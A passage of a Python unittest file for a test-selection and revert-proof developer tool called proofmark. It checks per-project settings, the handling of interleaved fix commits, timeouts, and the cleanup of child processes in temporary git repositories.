        # The files the default settings name, which this checkout lacks, are noted too (as `check` notes them).
        self.assertTrue(any(n.startswith("rules.file CONTRIBUTING.md not found") for n in s["notes"]), s["notes"])
        args = {k: f[k] for k in ("base", "head")}
        for name, r in (("select_tests", t.select_tests(**args, repo=f["path"])),
                        ("self_check", t.self_check(**args, repo=f["path"])),
                        ("check_weakened", t.check_weakened(**args, repo=f["path"]))):
            with self.subTest(tool=name):
                self.assertEqual(r["config"], rc.NO_FILE_NOTE)
        r = t.select_tests(**args, repo=f["path"])
        self.assertEqual(r["command"], "python -m pytest tests/test_app.py")  # the default tests.run_one

    def test_tests_settings_change_select_tests(self):
        toml = """[tests]
run_one = "pytest -q {files}"
map = []
rules = [{paths = '^src/', tests = ["tests/test_app.py"], why = "src changed: the app tests judge it"}]
line_rules = [{paths = '^src/', lines = 'split\\(', tests = ["tests/test_*.py"], why = "splits text"}]
[long_check]
command = "python long_check.py --part {part}"
list_parts = "python long_check.py --parts"
paths = '^docs/'
parallel = 2
"""
        f = configured(self, "fix", toml)
        r = t.select_tests(f["base"], f["head"], repo=f["path"])
        self.assertEqual(r["tests"], ["tests/test_app.py"])
        self.assertEqual(r["reasons"]["tests/test_app.py"],
                         ["src changed: the app tests judge it", "splits text", "changed test file"])
        self.assertNotIn("src/app.py changed", r["reasons"]["tests/test_app.py"])  # map = [] turned the default off
        self.assertEqual(r["command"], "pytest -q tests/test_app.py")
        docs = configured(self, "clean", toml)
        r = t.select_tests(docs["base"], docs["head"], repo=docs["path"])
        self.assertEqual(r["unmapped"], [])  # long_check.paths covers docs/ here
        self.assertEqual(r["long_check_paths"], ["docs/usage.md"])
        self.assertIn("python long_check.py --part <part>", r["long_check"])
        self.assertIn("2 at a time", r["long_check"])

    def test_select_tests_finds_tests_that_name_a_changed_file(self):
        # A test that reads a file's source (os.path.join(ROOT, "www", "js", "medlog.js")) has no tests.map rule
        # pointing at it; select_tests finds it by the file's name, as a whole word, or by its path.
        def setup(toml):
            f = configured(self, "clean", toml)
            repo = Path(f["path"])
            git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
                                            cwd=repo, check=True, capture_output=True)
            (repo / "www" / "js").mkdir(parents=True)
            (repo / "www" / "js" / "medlog.js").write_text("let a = 1;\n", encoding="utf-8")
            (repo / "tests" / "test_med_log.py").write_text(
                'src = open(os.path.join(ROOT, "www", "js", "medlog.js")).read()\n', encoding="utf-8")
            (repo / "tests" / "test_paths.py").write_text("P = 'www/js/medlog.js'\n", encoding="utf-8")
            (repo / "tests" / "test_json.py").write_text('P = "medlog.json"  # a different file\n', encoding="utf-8")
            (repo / "tests" / "test_other.py").write_text('P = "xmedlog.js"\n', encoding="utf-8")
            git("add", "-A")
            git("commit", "-q", "-m", "base")
            (repo / "www" / "js" / "medlog.js").write_text("let a = 2;\n", encoding="utf-8")
            git("commit", "-q", "-am", "change medlog.js")
            return t.select_tests("HEAD~1", "HEAD", repo=f["path"])

        r = setup('[tests]\nrun_one = "pytest -q {files}"\n')
        self.assertEqual(r["tests"], ["tests/test_med_log.py", "tests/test_paths.py"])
        self.assertEqual(r["reasons"]["tests/test_med_log.py"], ["names medlog.js (www/js/medlog.js changed)"])
        self.assertEqual(r["reasons"]["tests/test_paths.py"], ["names www/js/medlog.js"])
        self.assertEqual(r["unmapped"], [])
        r = setup('[tests]\nrun_one = "pytest -q {files}"\nmentions = false\n')
        self.assertEqual(r["tests"], [])
        self.assertEqual(r["unmapped"], ["www/js/medlog.js"])

    def test_mentions_find_a_changed_file_with_a_non_ascii_name(self):
        f = configured(self, "clean", '[tests]\nrun_one = "pytest -q {files}"\n')
        repo = Path(f["path"])
        git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
                                        cwd=repo, check=True, capture_output=True)
        (repo / "www").mkdir()
        (repo / "www" / "médlog.js").write_text("a\n", encoding="utf-8")
        (repo / "tests" / "test_med.py").write_text('P = "médlog.js"\n', encoding="utf-8")
        git("add", "-A")
        git("commit", "-q", "-m", "base")
        (repo / "www" / "médlog.js").write_text("b\n", encoding="utf-8")
        git("commit", "-q", "-am", "change")
        r = t.select_tests("HEAD~1", "HEAD", repo=f["path"])
        self.assertEqual(r["changed"], ["www/médlog.js"])
        self.assertEqual(r["tests"], ["tests/test_med.py"])

    def test_selfcheck_settings_change_the_classes(self):
        f = configured(self, "fix", '[selfcheck]\nclasses = ["TEST", "FAIL", "DOC"]\n')
        r = t.self_check(f["base"], f["head"], repo=f["path"])
        self.assertEqual([ln.split(":")[0] for ln in r["template"].splitlines()], ["FAIL", "DOC", "TEST"])
        report = GOOD_REPORT.format(head=f["head"][:12])
        # configured() writes its settings uncommitted, which check_weakened rightly flags; this test is about
        # the SELF-CHECK classes, so it sets that hit aside (it has its own tests).
        not_settings = lambda probs: [x for x in probs if ".proofmark.toml" not in x and "check-weakened" not in x]
        self.assertEqual(not_settings(t.verify_report(f["base"], report, repo=f["path"])["problems"]), [])
        self_check_lines = report.split("SELF-CHECK:")[1].split("DEVIATIONS:")[0]
        three = report.replace(self_check_lines,
                               " FAIL CLEAR src/app.py:13 DOC N/A (no docs) TEST CLEAR tests/test_app.py:14\n")
        self.assertEqual(not_settings(t.verify_report(f["base"], three, repo=f["path"])["problems"]), [])
        default = configured(self, "fix", "")
        self.assertIn("SELF-CHECK doesn't answer: ACC, ENC, IN, OUT, NET, CFG, DATA",
                      t.verify_report(default["base"], three.replace(f["head"][:12], default["head"][:12]),
                                      repo=default["path"])["problems"])
        ui = configured(self, "fix", "[ui]\npaths = '^src/'\n[selfcheck.paths]\nNET = 'app\\.py$'\n")
        r = t.self_check(ui["base"], ui["head"], repo=ui["path"])
        self.assertEqual(r["classes"], list(rc.CLASS_IDS))  # ui.paths brings A11Y and DESIGN in
        self.assertIn("A11Y", r["applies"])
        self.assertIn("DESIGN", r["applies"])
        self.assertIn("NET", r["applies"])  # selfcheck.paths overrides NET's pattern
        prop = configured(self, "fix", "[tests]\nproperty_paths = '^src/app'\n")
        self.assertTrue(any("property-style" in x for x in t.self_check(prop["base"], prop["head"],
                                                                         repo=prop["path"])["flags"]))
        self.assertEqual(t.self_check(**{k: f[k] for k in ("base", "head")}, repo=f["path"])["flags"], [])

    def test_proptest_counts_as_a_property_test(self):
        for line in ("proptest! {", "prop_assert_eq!(a, b);", "#[quickcheck]"):
            with self.subTest(line=line):
                f = configured(self, "fix", "[tests]\ndirs = ['tests/']\nfiles = '^tests/.*\\.(py|rs)$'\n"
                                            "property_paths = '^src/app'\n")
                git = lambda *a: subprocess.run(["git", *a], cwd=f["path"], check=True, capture_output=True)
                flags = lambda: t.self_check(f["base"], "HEAD", repo=f["path"])["flags"]
                self.assertTrue(any("property-style" in x for x in flags()))
                (Path(f["path"]) / "tests" / "props.rs").write_text(line + "\n", encoding="utf-8", newline="\n")
                git("add", "tests/props.rs")
                git("commit", "-q", "-m", "a property test")
                self.assertEqual(flags(), [])

    def test_selfcheck_notes_reach_self_check_for_classes_that_apply(self):
        toml = '[selfcheck.notes]\nFAIL = "Refuse on a bad parse."\nA11Y = "Works at 375 px."\n'
        f = configured(self, "fix", toml)
        r = t.self_check(f["base"], f["head"], repo=f["path"])
        self.assertIn("FAIL", r["applies"])
        self.assertEqual(r["notes"], {"FAIL": "Refuse on a bad parse."})  # A11Y isn't a class here without ui.paths
        self.assertNotIn("untrusted_notes", r)
        self.assertNotIn("Refuse on a bad parse", r["template"])
        # Trust follows content, so the untrusted file must differ from the trusted one above.
        u = configured(self, "fix", toml.replace("bad parse", "bad read"), trusted=False)
        r = t.self_check(u["base"], u["head"], repo=u["path"])
        self.assertNotIn("notes", r)
        self.assertEqual(r["untrusted_notes"], {"FAIL": "Refuse on a bad read."})
        self.assertIn("not rules", r["untrusted_notes_are"])
        plain = configured(self, "fix", "")
        r = t.self_check(plain["base"], plain["head"], repo=plain["path"])
        self.assertNotIn("notes", r)
        self.assertNotIn("untrusted_notes", r)

    def test_review_settings_change_review_package(self):
        toml = "[review]\nguard_pattern = '^\\s*return'\nrisks = [{name = \"core\", paths = '^src/'}]\n"
        f = configured(self, "fix", toml)
        r = t.review_package(f["base"], f["head"], repo=f["path"])
        self.addCleanup(lambda: os.path.exists(r["path"]) and os.remove(r["path"]))
        self.assertEqual(r["risks"], [{"risk": "core", "paths": ["src/app.py"]}])
        self.assertEqual([g["line"] for g in r["deleted_guards"]], ["return s.strip()"])
        # The file says so too: a reviewer reads the file, not the tool's answer.
        text = Path(r["path"]).read_text(encoding="utf-8")
        self.assertLess(text.index("## Risks"), text.index("## Diff"))
        self.assertLess(text.index("## Deleted guards"), text.index("## Diff"))
        self.assertIn("core: src/app.py", text)
        self.assertIn("`return s.strip()`", text.split("## Diff")[0])
        self.assertEqual(r["lines"], len(text.splitlines()))
        self.assertNotIn("read_in_parts", r)  # short: one read
        with mock.patch.object(t, "READ_IN_PARTS", 10):
            long = t.review_package(f["base"], f["head"], repo=f["path"])
        self.assertIn("in parts", long["read_in_parts"])
        self.assertIn(str(long["lines"]), long["read_in_parts"])
        plain = configured(self, "fix", "")
        p = t.review_package(plain["base"], plain["head"], repo=plain["path"])
        self.addCleanup(lambda: os.path.exists(p["path"]) and os.remove(p["path"]))
        self.assertEqual((p["risks"], p["deleted_guards"]), ([], []))
        head = Path(p["path"]).read_text(encoding="utf-8").split("## Diff")[0]
        self.assertIn("## Risks\n\nnone", head)
        self.assertIn("## Deleted guards\n\nnone", head)

    def test_review_package_keeps_a_diff_that_isnt_utf8(self):
        toml = "[review]\nrisks = [{name = \"core\", paths = '^src/'}]\n"
        f = configured(self, "fix", toml)
        repo = Path(f["path"])
        (repo / "src" / "latin.txt").write_bytes(b"caf\xe9\n")
        t.git(repo, "add", "-A")
        t.git(repo, "commit", "-q", "-m", "Latin-1 file")
        r = t.review_package(f["base"], "HEAD", repo=f["path"])
        self.addCleanup(lambda: os.path.exists(r["path"]) and os.remove(r["path"]))
        raw = Path(r["path"]).read_bytes()
        self.assertIn(b"+caf\xe9", raw)  # the diff's bytes are kept as they are
        self.assertLess(raw.index(b"## Risks"), raw.index(b"## Diff"))

    @unittest.skipUnless(os.name == "posix", "the test interpreter is a shell shim")
    def test_the_machines_test_python_runs_every_command(self):
        # A machine whose test interpreter isn't the python3 on the server's PATH (Playwright only in /opt/venv).
        shim_dir = Path(tempfile.mkdtemp(prefix="proofmark-py-"))
        self.addCleanup(shutil.rmtree, shim_dir, True)
        mark = shim_dir / "ran.txt"
        shim = shim_dir / "python3"
        shim.write_text(f'#!/bin/sh\necho "$@" >> "{mark}"\nexec "{sys.executable}" "$@"\n', encoding="utf-8")
        shim.chmod(0o755)
        f = configured(self, "fix", '[tests]\nrun_one = "python3 {files}"\n')
        with mock.patch.dict(os.environ, {"PROOFMARK_TEST_PYTHON": str(shim)}):
            sel = t.select_tests(f["base"], f["head"], repo=f["path"])
            self.assertEqual(sel["command"], f"{shim} tests/test_app.py")
            self.assertEqual(sel["commands"], [f"{shim} tests/test_app.py"])
            r = t.revert_proof(f["base"], f["head"], "python3 tests/test_app.py", repo=f["path"])
            self.assertTrue(r["proved"], r)
            self.assertEqual(mark.read_text(encoding="utf-8").count("tests/test_app.py"), 2)  # red and green
            self.assertEqual(t.with_test_python("cd x && python -m pytest; python3 y.py"),
                             f"cd x && {shim} -m pytest; {shim} y.py")
            self.assertEqual(t.with_test_python("pythonista run"), "pythonista run")
            for cmd, want in (("PYTHONPATH=src python -m pytest a.py", f"PYTHONPATH=src {shim} -m pytest a.py"),
                              ("timeout 60 python t.py", f"timeout 60 {shim} t.py"),
                              ("xvfb-run -a python3 -m pytest", f"xvfb-run -a {shim} -m pytest"),
                              ("(python t.py)", f"({shim} t.py)"),
                              ("a\npython3 t.py", f"a\n{shim} t.py"),
                              ("pip install python-dateutil python.txt ./python /x/python", None)):
                self.assertEqual(t.with_test_python(cmd), want or cmd, cmd)
        with mock.patch.dict(os.environ, {"PROOFMARK_TEST_PYTHON": str(shim_dir / "missing")}):
            with self.assertRaises(t.ToolError):
                t.revert_proof(f["base"], f["head"], "python3 tests/test_app.py", repo=f["path"])
        # A relative path is made absolute (the commands run in a temporary worktree), never through a symlink: a
        # venv's python is a link to the system one, and resolving it would lose the venv.
        link = shim_dir / "venvpy"
        link.symlink_to(shim)
        cwd = os.getcwd()
        os.chdir(shim_dir)
        self.addCleanup(os.chdir, cwd)
        with mock.patch.dict(os.environ, {"PROOFMARK_TEST_PYTHON": "venvpy"}):
            self.assertEqual(t.test_python(), os.path.join(os.getcwd(), "venvpy"))
        # A path the shell would have to quote is refused rather than half-quoted inside a quoted command.
        spaced = shim_dir / "my py"
        spaced.symlink_to(shim)
        with mock.patch.dict(os.environ, {"PROOFMARK_TEST_PYTHON": str(spaced)}):
            with self.assertRaises(t.ToolError):
                t.test_python()
        self.assertEqual(t.with_test_python("python3 y.py"), "python3 y.py")  # unset: unchanged

    def test_long_check_parallel_follows_the_machine(self):
        toml = ("[long_check]\ncommand = \"run-part {part}\"\nlist_parts = \"list-parts\"\nparallel = 4\n"
                "paths = '^src/'\n")
        f = configured(self, "fix", toml)
        self.assertIn("4 at a time", t.select_tests(f["base"], f["head"], repo=f["path"])["long_check"])
        with mock.patch.dict(os.environ, {"PROOFMARK_LONG_CHECK_PARALLEL": "7"}):
            self.assertIn("7 at a time", t.select_tests(f["base"], f["head"], repo=f["path"])["long_check"])

    def test_one_process_serves_two_projects_each_with_its_own_settings(self):
        a = configured(self, "fix", '[project]\nname = "alpha"\n[tests]\nrun_one = "alpha-test {files}"\n')
        b = configured(self, "fix", '[project]\nname = "beta"\n[tests]\nrun_one = "beta-test {files}"\n'
                                    '[selfcheck]\nclasses = ["FAIL", "TEST"]\n')

        async def go():
            out = []
            async with Client(build_main_server()) as c:
                for f in (a, b, a, b):
                    args = {"base": f["base"], "head": f["head"], "repo": f["path"]}
                    sel = (await c.call_tool("select_tests", args)).structured_content
                    chk = (await c.call_tool("self_check", args)).structured_content
                    cfg = (await c.call_tool("project_config", {"repo": f["path"]})).structured_content
                    out.append((sel["command"], len(chk["template"].splitlines()), cfg["values"]["project"]["name"]))
            return out
        self.assertEqual(run(go()), [("alpha-test tests/test_app.py", len(rc.DEFAULT_CLASSES), "alpha"),
                                     ("beta-test tests/test_app.py", 2, "beta")] * 2)
        # An edit is seen on the next call, without a restart.
        p = Path(b["path"]) / ".proofmark.toml"
        p.write_text('[tests]\nrun_one = "gamma {files}"\n', encoding="utf-8")
        os.utime(p, ns=(time.time_ns() + 10**9,) * 2)
        self.assertIsNone(t.select_tests(b["base"], b["head"], repo=b["path"])["command"])  # the edit isn't trusted
        rc.trust(b["path"])
        self.assertEqual(t.select_tests(b["base"], b["head"], repo=b["path"])["command"], "gamma tests/test_app.py")

    def test_server_text_is_generic(self):
        self.assertEqual(DEFAULT_PORT, 8766)
        self.assertIn("project_config", MAIN_INSTRUCTIONS)
        for word in ("Sanguity", "sanguity", "DeterminismAudit", "audit_status"):
            for path in ("tools.py", "server.py", "github.py", "selfcheck.py", "__init__.py"):
                with self.subTest(word=word, file=path):
                    self.assertNotIn(word, (Path(t.__file__).parent / path).read_text(encoding="utf-8"))
        with mock.patch.dict(os.environ, {"PROOFMARK_TRANSCRIPTS": "", "CLAUDE_CONFIG_DIR": "/cfg"}):
            globs = transcripts_globs("/work/shop")
            self.assertTrue(any(g.endswith("-work-shop") for g in globs), globs)
            self.assertTrue(all(g.startswith(os.path.join("/cfg", "projects")) for g in globs), globs)
        with mock.patch.dict(os.environ, {"PROOFMARK_TRANSCRIPTS": os.pathsep.join(["/x/a*", "/x/b*"])}):
            self.assertEqual(transcripts_globs(None), ["/x/a*", "/x/b*"])  # split as metrics splits it
            self.assertEqual(transcripts_globs("/work/shop"), ["/x/a*", "/x/b*"])


def git_repo(tmp: Path) -> callable:
    """A throwaway repository in tmp, and a runner for git in it."""
    import subprocess as sp
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.invalid",
           "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.invalid"}

    def run(*a):
        return sp.run(["git", *a], cwd=tmp, check=True, capture_output=True, text=True, env=env).stdout.strip()
    run("init", "-q", "-b", "main")
    run("config", "core.autocrlf", "false")
    return run


class InterleavedProofs(unittest.TestCase):
    """revert_proof's fix_commits and revert_proofs: a task's test/fix pairs interleaved in one branch (Sanguity
    batch 2: one proof reverted 19 files, another couldn't be made because its test was corrected after the fix)."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="interleaved-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        run = self.run_git = git_repo(self.tmp)
        py = Path(sys.executable).as_posix()
        self.cmd = lambda name: f'"{py}" tests/test_{name}.py'

        def write(rel, text):
            p = self.tmp / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8", newline="\n")

        def commit(msg, **files):
            for rel, text in files.items():
                write(rel.replace("__", "/").replace("_DOT_", "."), text)
            run("add", "-A")
            run("commit", "-q", "-m", msg)
            return run("rev-parse", "HEAD")

        test = ("import sys\nsys.path.insert(0, 'src')\nfrom {m} import f\nassert f() == {want}, f()\n")
        self.base = commit("base", src__a_DOT_py="def f():\n    return 0\n", src__b_DOT_py="def f():\n    return 0\n",
                           tests__keep_DOT_txt="")
        self.test_a = commit("test a", tests__test_a_DOT_py=test.format(m="a", want=2))  # wrong at first: 2
        self.fix_a = commit("fix a", src__a_DOT_py="def f():\n    return 1\n")
        self.test_b = commit("test b", tests__test_b_DOT_py=test.format(m="b", want=1))
        self.fix_b = commit("fix b", src__b_DOT_py="def f():\n    return 1\n")
        self.head = commit("correct test a", tests__test_a_DOT_py=test.format(m="a", want=1))

    def test_only_the_named_commits_are_reverted(self):
        whole = t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp))
        self.assertEqual(sorted(whole["reverted_files"]), ["src/a.py", "src/b.py"])
        r = t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp), fix_commits=[self.fix_a[:9]])
        self.assertTrue(r["proved"], r)
        self.assertEqual(r["reverted_files"], ["src/a.py"])
        self.assertEqual(r["fix_commits"], [self.fix_a])
        self.assertIn("fix a", r["line"])
        # Its test, as corrected after the fix, is the one run: head's tests stay in place.
        self.assertEqual(self.run_git("status", "--porcelain"), "")
        self.assertEqual(self.run_git("worktree", "list").count("\n"), 0)

    def test_a_fix_commit_outside_the_range_or_that_later_commits_rewrote_is_refused(self):
        with self.assertRaisesRegex(t.ToolError, "isn't in"):
            t.revert_proof(self.fix_a, self.head, self.cmd("a"), repo=str(self.tmp), fix_commits=[self.fix_a])
        with self.assertRaisesRegex(t.ToolError, "no non-test"):
            t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp), fix_commits=[self.test_a])
        later = self.run_git("rev-parse", "HEAD")
        (self.tmp / "src" / "a.py").write_text("def f():\n    return 3 - 2\n", encoding="utf-8", newline="\n")
        self.run_git("commit", "-qam", "rewrite a")
        head = self.run_git("rev-parse", "HEAD")
        self.assertNotEqual(later, head)
        with self.assertRaisesRegex(t.ToolError, "later commit") as e:
            t.revert_proof(self.base, head, self.cmd("a"), repo=str(self.tmp), fix_commits=[self.fix_a])
        # MCP test round b5: it said "the same lines" and named nothing. It names the later commits to those files.
        self.assertIn("the same or adjacent lines", str(e.exception))
        self.assertIn(f"{head[:7]} rewrite a", str(e.exception))
        self.assertNotIn("fix b", str(e.exception))  # a later commit to another file isn't named
        self.assertEqual(self.run_git("worktree", "list").count("\n"), 0)  # cleaned up after the refusal

    def test_a_reversed_range_is_refused(self):
        # MCP test round b6: head older than base ran, and blamed the test ("fails on head too").
        with self.assertRaisesRegex(t.ToolError, "isn't built on"):
            t.revert_proof(self.head, self.base, self.cmd("a"), repo=str(self.tmp))
        with self.assertRaisesRegex(t.ToolError, "isn't built on"):
            t.revert_proof(self.fix_b, self.fix_a, self.cmd("a"), repo=str(self.tmp))

    def test_a_timeout_must_be_more_than_zero(self):
        # MCP test round b7: timeout=0 or -1 ran, and reported "didn't finish in -1s".
        f = t.fixture_repo("fix")
        self.addCleanup(shutil.rmtree, f["path"], True)
        rc.trust(f["path"])
        for bad in (0, -1, True, "600", 1.5):
            with self.subTest(timeout=bad):
                with self.assertRaisesRegex(t.ToolError, "timeout must be a whole number of seconds, more than 0"):
                    t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp), timeout=bad)
                with self.assertRaisesRegex(t.ToolError, "timeout must be"):
                    t.test_first(self.base, self.head, self.cmd("a"), repo=str(self.tmp), timeout=bad)
                with self.assertRaisesRegex(t.ToolError, "timeout must be"):
                    t.verify(self.base, self.head, test_command=self.cmd("a"), repo=str(self.tmp), timeout=bad)
                with self.assertRaisesRegex(t.ToolError, "timeout must be"):
                    t.check_coverage(repo=f["path"], timeout=bad)

    @unittest.skipUnless(os.name == "posix", "process groups")
    def test_a_timeout_stops_the_commands_children(self):
        # MCP test round w1: only sh was killed; its children kept running in the removed worktree.
        pids = self.tmp.parent / f"{self.tmp.name}-pids.txt"
        self.addCleanup(lambda: pids.exists() and pids.unlink())
        r = t.revert_proof(self.base, self.head, f"sleep 30 & echo $! >> '{pids}'; wait", repo=str(self.tmp),
                           timeout=1)
        self.assertFalse(r["proved"])
        self.assertIn("timed out", r["line"])
        found = [int(x) for x in pids.read_text(encoding="utf-8").split()]
        self.assertEqual(len(found), 2)  # the red run and the green run

        def alive(pid):
            try:
                state = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
            except OSError:
                return False
            return state not in ("Z", "X")
        deadline = time.time() + 5
        while any(alive(p) for p in found) and time.time() < deadline:
            time.sleep(0.1)
        self.assertEqual([p for p in found if alive(p)], [])

    def test_verify_says_incomplete_for_interleaved_tasks_without_fix_commits(self):
        # MCP test round u1: verify reverted both fixes at once and said PASS; an agent stops at that PASS.
        r = t.verify(self.base, self.head, kind="fix", test_command=self.cmd("a"), repo=str(self.tmp))
        self.assertEqual(r["steps"]["proof"]["status"], "incomplete", r)
        self.assertEqual(r["verdict"], "incomplete", r)
        self.assertIn("fix_commits", r["steps"]["proof"]["reason"])
        self.assertIn("revert_proofs", r["steps"]["proof"]["reason"])
        self.assertTrue(r["summary"].startswith("INCOMPLETE"), r["summary"])
        ok = t.verify(self.base, self.head, kind="fix", test_command=self.cmd("a"), repo=str(self.tmp),
                      fix_commits=[self.fix_a])
        self.assertEqual(ok["steps"]["proof"]["status"], "pass", ok)
        self.assertIn("fix a", ok["steps"]["proof"]["line"])
        self.assertEqual(ok["verdict"], "pass", ok)
        # One task's test then fix is not interleaved.
        one = t.verify(self.base, self.fix_a, kind="fix", test_command=self.cmd("a") + "; true", repo=str(self.tmp))
        self.assertNotEqual(one["steps"]["proof"]["status"], "incomplete", one)

    def test_fix_commits_of_separate_fixes_are_refused(self):
        # MCP test rerun n1: fix_commits naming two tasks' fixes reverted them together and called the joint proof
        # proved, though only one of the tests bites.
        with self.assertRaisesRegex(t.ToolError, "separate fixes") as e:
            t.revert_proof(self.base, self.head, self.cmd("b"), repo=str(self.tmp),
                           fix_commits=[self.fix_a, self.fix_b])
        msg = str(e.exception)
        self.assertIn(f"{self.test_b[:7]} test b", msg)  # the tests-only commit between them
        self.assertIn("revert_proofs", msg)
        self.assertEqual(self.run_git("worktree", "list").count("\n"), 0)
        v = t.verify(self.base, self.head, kind="fix", test_command=self.cmd("b"), repo=str(self.tmp),
                     fix_commits=[self.fix_a, self.fix_b])
        self.assertEqual(v["steps"]["proof"]["status"], "incomplete", v)
        self.assertEqual(v["verdict"], "incomplete", v)
        self.assertIn("test b", v["summary"])
        # One fix's commits with nothing tests-only between them still go together.
        c, test_c = self.tmp / "src" / "c.py", self.tmp / "tests" / "test_c.py"
        c.write_text("def f():\n    return 0\n", encoding="utf-8", newline="\n")
        test_c.write_text("import sys\nsys.path.insert(0, 'src')\nfrom c import f\nassert f() == 1, f()\n",
                          encoding="utf-8", newline="\n")
        self.run_git("add", "-A")
        self.run_git("commit", "-qm", "test c")
        c.write_text("def f():\n    return 1\n", encoding="utf-8", newline="\n")
        self.run_git("commit", "-qam", "fix c, part one")
        c.write_text("def f():\n    return 1\n\n\n# fixed\n", encoding="utf-8", newline="\n")
        self.run_git("commit", "-qam", "fix c, part two")
        r = t.revert_proof(self.head, "HEAD", self.cmd("c"), repo=str(self.tmp), fix_commits=["HEAD~1", "HEAD"])
        self.assertTrue(r["proved"], r)
        self.assertEqual(len(r["fix_commits"]), 2)
        for doc in (t.revert_proof.__doc__, t.verify.__doc__):
            self.assertIn("one fix's commits", " ".join(doc.split()))

    def test_a_pass_on_one_fix_of_an_interleaved_range_says_the_others_need_their_own(self):
        # MCP test rerun n2: PASS with fix_commits for one fix, while another fix in the range was never proved.
        r = t.verify(self.base, self.head, kind="fix", test_command=self.cmd("b"), repo=str(self.tmp),
                     fix_commits=[self.fix_b])
        self.assertEqual(r["verdict"], "pass", r)
        self.assertIn("covers only", r["summary"])
        self.assertIn(f"{self.fix_a[:7]} fix a", r["summary"])
        self.assertIn("own proof", r["summary"])
        # Not said when the named commits are every fix of the range.
        py = Path(sys.executable).as_posix()
        check_a = f'"{py}" -c "import sys; sys.path.insert(0, \'src\'); import a; assert a.f() == 1"'
        one = t.verify(self.base, self.test_b, kind="fix", test_command=check_a, repo=str(self.tmp),
                       fix_commits=[self.fix_a])
        self.assertEqual(one["verdict"], "pass", one)
        self.assertNotIn("own proof", one["summary"])

    @unittest.skipUnless(os.name == "posix", "process groups")
    def test_a_run_that_ends_normally_leaves_no_child(self):
        # MCP test rerun n3: a background child of the test command outlived the run (and the temporary worktree).
        pids = self.tmp.parent / f"{self.tmp.name}-bg-pids.txt"
        self.addCleanup(lambda: pids.exists() and pids.unlink())
        res = t._run_in(self.tmp, f"sleep 30 >/dev/null 2>&1 & echo $! >> '{pids}'; true", 30)
        self.assertEqual(res["exit"], 0, res)
        v = t.verify(self.base, self.head, kind="other",
                     test_command=f"sleep 30 >/dev/null 2>&1 & echo $! >> '{pids}'; true", repo=str(self.tmp))
        self.assertEqual(v["steps"]["tests"]["status"], "pass", v)
        found = [int(x) for x in pids.read_text(encoding="utf-8").split()]
        self.assertEqual(len(found), 2)

        def alive(pid):
            try:
                state = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
            except OSError:
                return False
            return state not in ("Z", "X")
        deadline = time.time() + 5
        while any(alive(p) for p in found) and time.time() < deadline:
            time.sleep(0.1)
        self.assertEqual([p for p in found if alive(p)], [])

    def test_select_tests_and_verify_refuse_a_reversed_range(self):
        # MCP test rerun n7: they ran the reversed diff, and verify failed the weakened check on it.
        with self.assertRaises(t.ToolError) as proof:
            t.revert_proof(self.head, self.base, self.cmd("a"), repo=str(self.tmp))
        with self.assertRaises(t.ToolError) as sel:
            t.select_tests(self.head, self.base, repo=str(self.tmp))
        with self.assertRaises(t.ToolError) as ver:
            t.verify(self.head, self.base, kind="other", test_command=self.cmd("a"), repo=str(self.tmp))
        self.assertIn("isn't built on", str(proof.exception))
        self.assertEqual(str(sel.exception), str(proof.exception))
        self.assertEqual(str(ver.exception), str(proof.exception))

    def test_verify_runs_every_selected_test(self):
        # MCP test round b1: verify ran select_tests' `command`, every test in one run_one; with a run_one that takes
        # one file (`python3 {files}`) only the first test ran, and a broken b passed.
        py = Path(sys.executable).as_posix()
        (self.tmp / ".proofmark.toml").write_text(f"[tests]\nrun_one = '\"{py}\" {{files}}'\n", encoding="utf-8")
        rc.trust(str(self.tmp))
        (self.tmp / "src" / "b.py").write_text("def f():\n    return 7\n", encoding="utf-8", newline="\n")
        self.run_git("commit", "-qam", "break b")
        r = t.verify(self.base, "HEAD", kind="other", repo=str(self.tmp))
        tests = r["steps"]["tests"]
        self.assertEqual(tests["status"], "fail", r)
        self.assertEqual(len(tests["commands"]), 2, tests)
        self.assertEqual([f["command"] for f in tests["failures"]], [c for c in tests["commands"] if "test_b" in c])
        self.assertEqual(r["verdict"], "fail")
        self.assertIn("test_b", r["summary"])
        # The description and the template say what each form is.
        doc = " ".join(t.select_tests.__doc__.split())
        self.assertIn("`commands` has one tests.run_one call per test file", doc)
        self.assertIn("runs only the first test in `command`", doc)
        template = (Path(t.PLUGIN_ROOT) / "templates" / "proofmark.toml").read_text(encoding="utf-8")
        self.assertIn("one path per command in its `commands`", " ".join(template.replace("#", " ").split()))

    def test_every_line_names_its_command(self):
        # MCP test round b8/u6: a "not shown" line left out its command, so in a batch you couldn't tell which failed;
        # and each result repeated its line.
        proofs = [{"base": self.base, "head": self.head, "test_command": self.cmd("a"), "fix_commits": [self.fix_a]},
                  {"base": self.base, "head": self.head, "test_command": self.cmd("b"), "fix_commits": [self.fix_a]},
                  {"base": self.base, "head": self.head, "test_command": self.cmd("b"), "fix_commits": ["nope"]}]
        r = t.revert_proofs(proofs, repo=str(self.tmp))
        self.assertEqual([x["proved"] for x in r["results"]], [True, False, False])
        for line, p in zip(r["lines"], proofs):
            self.assertIn(p["test_command"], line)
        self.assertTrue(r["lines"][1].startswith("REVERT PROOF: not shown"), r["lines"][1])
        self.assertTrue(all("line" not in x for x in r["results"]), r["results"])
        self.assertIn("malformed proof", t.revert_proofs.__doc__)

    @unittest.skipIf(os.name == "nt", "Windows forbids * in a file name")
    def test_a_file_name_is_never_a_pattern(self):
        # Review: a fix file named `t*` matched tests/test_a.py as a pathspec, so the test was reverted too and a fix
        # with no code in it "proved".
        (self.tmp / "tests" / "test_c.py").write_text("raise SystemExit(1)\n", encoding="utf-8")
        self.run_git("add", "-A")
        self.run_git("commit", "-qm", "failing test c")
